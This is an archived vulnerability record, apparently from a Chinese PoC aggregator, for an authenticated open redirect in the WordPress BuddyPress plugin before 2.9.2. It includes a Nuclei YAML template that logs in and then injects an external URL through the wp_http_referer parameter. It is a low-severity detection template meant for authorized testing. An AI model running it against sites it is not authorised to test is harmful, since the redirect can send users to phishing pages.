---
title: 'wp-buddypress-open-redirect: WordPress BuddyPress < 2.9.2 - Authenticated Open Redirect'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress BuddyPress
published: '2025-12-12'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-buddypress-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/cSrt8zBxEDN4TMT2xfz6_T5GAJ7dUsXzO8bwYROkOqmCEDRw0N6u_GieBGe52Y45rS_ehW1cgxCx4Y0EKGsX6QRFMt6kQKgLwT0Gm-bnD0TgIOX_UqJvStw9CzVCKu8-
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://hackerone.com/reports/277502
- https://cve.imfht.com/poc_detail/97f7a1145121920e3a6a06830dc85a03f28ce841
---

# wp-buddypress-open-redirect: WordPress BuddyPress < 2.9.2 - Authenticated Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cSrt8zBxEDN4TMT2xfz6_T5GAJ7dUsXzO8bwYROkOqmCEDRw0N6u_GieBGe52Y45rS_ehW1cgxCx4Y0EKGsX6QRFMt6kQKgLwT0Gm-bnD0TgIOX_UqJvStw9CzVCKu8-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress BuddyPress
- **收录日期**：2025-12-12
- **PoC 状态**：Public

## 描述

WordPress BuddyPress plugin before 2.9.2 contains an authenticated open redirect vulnerability via the wp_http_referer parameter on the bp-profile-edit admin page. After updating profile, the Back to Users link redirects to the attacker-specified URL.

## PoC

```yaml
id: wp-buddypress-open-redirect

info:
  name: WordPress BuddyPress < 2.9.2 - Authenticated Open Redirect
  author: 0x_Akoko
  severity: low
  description: |
    WordPress BuddyPress plugin before 2.9.2 contains an authenticated open redirect vulnerability via the wp_http_referer parameter on the bp-profile-edit admin page. After updating profile, the Back to Users link redirects to the attacker-specified URL.
  reference:
    - https://hackerone.com/reports/277502
    - https://buddypress.org/2017/11/buddypress-2-9-2-security-and-maintenance-release/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:H/UI:R/S:U/C:N/I:L/A:N
    cvss-score: 2.4
    cwe-id: CWE-601
  metadata:
    verified: true
    max-request: 2
  tags: wordpress,wp-plugin,vuln,buddypress,redirect,authenticated

flow: http(1) && http(2)

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        log={{username}}&pwd={{password}}&wp-submit=Log+In

    matchers:
      - type: dsl
        dsl:
          - status_code == 302
          - contains(header, "wordpress_logged_in")
        condition: and
        internal: true

  - raw:
      - |
        GET /wp-admin/users.php?page=bp-profile-edit&wp_http_referer=https%3A%2F%2Foast.pro&updated=1 HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - status_code == 200
          - contains(content_type, "text/html")
          - contains_all(body, "href=\"https://oast.pro\"", "Back to Users")
        condition: and
# digest: 490a00463044022074e10658c01f3df0cb36b2ccdf6fb8e7bc6807e87a95b925911d41dde4c64c8602202ee08c53beecb595f0e95bcb600bdf3b4cf04a57d55629f9ce97914bf696d93e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-buddypress-open-redirect-wordpress-buddypress-2-9-2-authenticated-open-redirect.yaml`](../../pocs/2025/2025_wp-buddypress-open-redirect-wordpress-buddypress-2-9-2-authenticated-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-buddypress-open-redirect.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://hackerone.com/reports/277502
- https://cve.imfht.com/poc_detail/97f7a1145121920e3a6a06830dc85a03f28ce841
